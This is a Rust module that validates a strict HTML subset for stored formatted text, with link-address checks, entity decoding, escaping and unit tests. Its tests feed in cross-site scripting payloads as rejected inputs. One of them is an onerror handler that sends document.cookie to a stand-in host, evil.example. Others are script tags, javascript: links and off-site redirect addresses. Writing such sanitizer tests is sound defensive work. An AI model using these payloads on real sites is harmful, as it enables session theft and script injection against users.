//! Formatted text: a small, strict HTML subset.
//!
//! Allowed elements and where they may appear:
//!
//! | Element | Attributes | Allowed in |
//! |---|---|---|
//! | `p`, `h2`, `h3`, `h4` | none | top level, `blockquote`, `li` |
//! | `ul`, `ol` | none | top level, `blockquote`, `li` |
//! | `li` | none | `ul`, `ol` only |
//! | `blockquote` | none | top level |
//! | `strong`, `em` | none | inside a block or `li` |
//! | `a` | `href` (required: `https:`, `http:`, `mailto:`, `tel:`, `/` or `#`) | inside a block or `li`, not inside another `a` |
//! | `br` | none (void, `<br>` or `<br/>`) | inside a block or `li` |
//!
//! Text must sit inside a block. Entities: `&amp; &lt; &gt; &quot; &#39; &nbsp;` and numeric
//! references. No comments, scripts, styles, classes or other attributes. `h1` is the page
//! title's, so it is not allowed here. Anything stored has passed [`check`], so templates can
//! output it as is.

const BLOCKS: &[&str] = &["p", "h2", "h3", "h4", "ul", "ol", "blockquote"];
const INLINE: &[&str] = &["strong", "em", "a"];

/// The visible text of a valid fragment, with blocks separated by newlines.
#[derive(Debug, PartialEq)]
pub struct Checked {
    pub text: String,
}

pub fn check(input: &str) -> Result<Checked, String> {
    let mut stack: Vec<&str> = Vec::new();
    let mut text = String::new();
    let mut rest = input;
    while !rest.is_empty() {
        if let Some(after) = rest.strip_prefix('<') {
            let end = after
                .find('>')
                .ok_or("A tag is not closed with >.".to_string())?;
            let tag = &after[..end];
            rest = &after[end + 1..];
            if let Some(name) = tag.strip_prefix('/') {
                let name = name.trim_end();
                match stack.pop() {
                    Some(open) if open == name => {
                        if BLOCKS.contains(&name) || name == "li" {
                            text.push('\n');
                        }
                    }
                    Some(open) => {
                        return Err(format!("</{name}> closes <{open}>, which is not allowed."));
                    }
                    None => return Err(format!("</{name}> has no opening tag.")),
                }
                continue;
            }
            let (name, attrs, self_closing) = split_tag(tag)?;
            // Settings › Text formats can turn groups of these off.
            if let Some(why) = crate::settings::runtime::format_refused(name) {
                return Err(why.into());
            }
            let parent = stack.last().copied();
            check_placement(name, parent, &stack)?;
            match name {
                "a" => check_link_attrs(attrs)?,
                _ if !attrs.trim().is_empty() => {
                    return Err(format!("<{name}> cannot have attributes."));
                }
                _ => {}
            }
            if name == "br" {
                text.push('\n');
                continue;
            }
            if self_closing {
                return Err(format!("<{name}/> is not allowed; use <{name}></{name}>."));
            }
            stack.push(name);
        } else {
            let next = rest.find('<').unwrap_or(rest.len());
            let chunk = &rest[..next];
            rest = &rest[next..];
            let decoded = decode_entities(chunk)?;
            if !decoded.trim().is_empty() {
                match stack.last() {
                    None => return Err("Text must be inside a paragraph, heading or list.".into()),
                    Some(&"ul") | Some(&"ol") => {
                        return Err("Text in a list must be inside a list item.".into());
                    }
                    Some(&"blockquote") => {
                        return Err("Text in a quote must be inside a paragraph.".into());
                    }
                    _ => {}
                }
            }
            text.push_str(&decoded);
        }
    }
    if let Some(open) = stack.last() {
        return Err(format!("<{open}> is not closed."));
    }
    Ok(Checked { text })
}

fn split_tag(tag: &str) -> Result<(&str, &str, bool), String> {
    let (tag, self_closing) = match tag.strip_suffix('/') {
        Some(t) => (t, true),
        None => (tag, false),
    };
    let name_end = tag
        .find(|c: char| c.is_ascii_whitespace())
        .unwrap_or(tag.len());
    let name = &tag[..name_end];
    if name.is_empty() || name.starts_with('!') || name.starts_with('?') {
        return Err("Comments and declarations are not allowed.".into());
    }
    let name = ALLOWED
        .iter()
        .copied()
        .find(|a| *a == name)
        .ok_or_else(|| format!("<{name}> is not allowed in formatted text."))?;
    Ok((name, &tag[name_end..], self_closing))
}

const ALLOWED: &[&str] = &[
    "p",
    "h2",
    "h3",
    "h4",
    "ul",
    "ol",
    "li",
    "blockquote",
    "strong",
    "em",
    "a",
    "br",
];

fn check_placement(name: &str, parent: Option<&str>, stack: &[&str]) -> Result<(), String> {
    let ok = match name {
        "li" => matches!(parent, Some("ul") | Some("ol")),
        "blockquote" => parent.is_none(),
        _ if BLOCKS.contains(&name) => matches!(parent, None | Some("blockquote") | Some("li")),
        _ => {
            // Inline: inside a text block or list item, never directly in a list or quote.
            let in_text = matches!(
                parent,
                Some("p" | "h2" | "h3" | "h4" | "li" | "strong" | "em" | "a")
            );
            in_text && !(name == "a" && stack.contains(&"a"))
        }
    };
    if ok {
        Ok(())
    } else if INLINE.contains(&name) || name == "br" {
        Err(format!(
            "<{name}> must be inside a paragraph, heading or list item."
        ))
    } else {
        Err(format!(
            "<{name}> is not allowed inside {}.",
            parent.map_or("the top level".to_string(), |p| format!("<{p}>"))
        ))
    }
}

fn check_link_attrs(attrs: &str) -> Result<(), String> {
    let attrs = attrs.trim();
    let value = attrs
        .strip_prefix("href=\"")
        .and_then(|v| v.strip_suffix('"'))
        .filter(|v| !v.contains('"') && !v.contains('<'))
        .ok_or("A link needs one attribute, href=\"...\", and nothing else.")?;
    let href = decode_entities(value)?;
    if safe_href(&href) {
        Ok(())
    } else {
        Err(format!(
            "The link address {href} must start with https://, http://, mailto:, tel:, / or #."
        ))
    }
}

/// `input` as it goes into a page: as it is when it passes [`check`], escaped when it does
/// not. Everything stored was checked when it was saved, so this changes nothing for it.
/// It is the second lock: a value that reached the database another way (a field that was
/// plain text when it was written, an imported configuration) shows as text, never runs.
pub fn trusted(input: &str) -> std::borrow::Cow<'_, str> {
    if check(input).is_ok() {
        std::borrow::Cow::Borrowed(input)
    } else {
        std::borrow::Cow::Owned(escape(input))
    }
}

pub fn safe_href(href: &str) -> bool {
    // Browsers drop tabs and newlines from an address and read `\` as `/`, so `/\evil.example`
    // and `/<tab>/evil.example` would leave the site: neither belongs in an address.
    if href.contains('\\') || href.chars().any(|c| c.is_control()) {
        return false;
    }
    let lower = href.trim_start().to_ascii_lowercase();
    ["https://", "http://", "mailto:", "tel:"]
        .iter()
        .any(|p| lower.starts_with(p) && lower.len() > p.len())
        || (lower.starts_with('/') && !lower.starts_with("//"))
        || lower.starts_with('#')
}

pub(crate) fn decode_entities(s: &str) -> Result<String, String> {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(i) = rest.find('&') {
        out.push_str(&rest[..i]);
        let after = &rest[i + 1..];
        let end = after
            .find(';')
            .filter(|e| *e <= 10)
            .ok_or("Write & as &amp;.")?;
        let ent = &after[..end];
        let ch = match ent {
            "amp" => '&',
            "lt" => '<',
            "gt" => '>',
            "quot" => '"',
            "#39" | "apos" => '\'',
            "nbsp" => '\u{a0}',
            _ => {
                let n = if let Some(hex) = ent.strip_prefix("#x").or(ent.strip_prefix("#X")) {
                    u32::from_str_radix(hex, 16).ok()
                } else if let Some(dec) = ent.strip_prefix('#') {
                    dec.parse().ok()
                } else {
                    None
                };
                n.and_then(char::from_u32)
                    .ok_or_else(|| format!("&{ent}; is not an entity we accept."))?
            }
        };
        out.push(ch);
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    Ok(out)
}

/// Percent-encode a query value (as `admin::gate::enc`).
pub fn enc(s: &str) -> String {
    url::form_urlencoded::byte_serialize(s.as_bytes()).collect()
}

/// Escapes text for HTML element content and double-quoted attributes.
pub fn escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for c in s.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(c),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// What was not checked on the way in is text on the way out.
    #[test]
    fn unchecked_markup_is_shown_as_text() {
        let good = "<p>Open <strong>8 to 4</strong>. <a href=\"/hours\">Hours</a></p>";
        assert_eq!(trusted(good), good);
        for bad in [
            "<img src=x onerror=\"fetch('//evil.example/'+document.cookie)\">",
            "<script>alert(1)</script>",
            "<p onclick=\"x()\">Hi</p>",
            "<p><a href=\"javascript:alert(1)\">x</a></p>",
            "Plain words & no block",
            "<p><a href=\"/\\evil.example\">x</a></p>",
        ] {
            let out = trusted(bad);
            assert!(!out.contains('<'), "{bad} -> {out}");
        }
    }

    #[test]
    fn accepts_the_subset() {
        let ok = [
            "<p>Hello <strong>there</strong> &amp; <em>welcome</em>.</p>",
            "<h2>Fees</h2><ul><li>One</li><li><a href=\"/permits\">Two</a></li></ul>",
            "<blockquote><p>Quoted<br>line</p></blockquote>",
            "<ol><li><p>Para in item</p><ul><li>nested</li></ul></li></ol>",
            "<p><a href=\"mailto:x@example.org\">Mail</a> <a href=\"https://a.b/?x=1&amp;y=2\">x</a></p>",
            "",
            "\n<p>x</p>\n",
        ];
        for s in ok {
            assert!(check(s).is_ok(), "{s}: {:?}", check(s));
        }
        assert_eq!(
            check("<p>a &amp; b</p><p>c</p>").unwrap().text,
            "a & b\nc\n"
        );
    }

    #[test]
    fn rejects_everything_else() {
        let bad = [
            "<script>alert(1)</script>",
            "<p onclick=\"x\">a</p>",
            "<p class=\"x\">a</p>",
            "<a href=\"javascript:alert(1)\">x</a>",
            "<p><a href=\"javascript:alert(1)\">x</a></p>",
            "<p><a href=\"//evil.example\">x</a></p>",
            "<p>unclosed",
            "<p>a</em>",
            "loose text",
            "<ul>text</ul>",
            "<li>x</li>",
            "<p><p>x</p></p>",
            "<h1>Title</h1>",
            "<!-- c --><p>x</p>",
            "<p>a & b</p>",
            "<p><a href=\"/x\"><a href=\"/y\">x</a></a></p>",
            "<p><img src=x></p>",
            "<strong>x</strong>",
        ];
        for s in bad {
            assert!(check(s).is_err(), "{s} should be rejected");
        }
    }
}
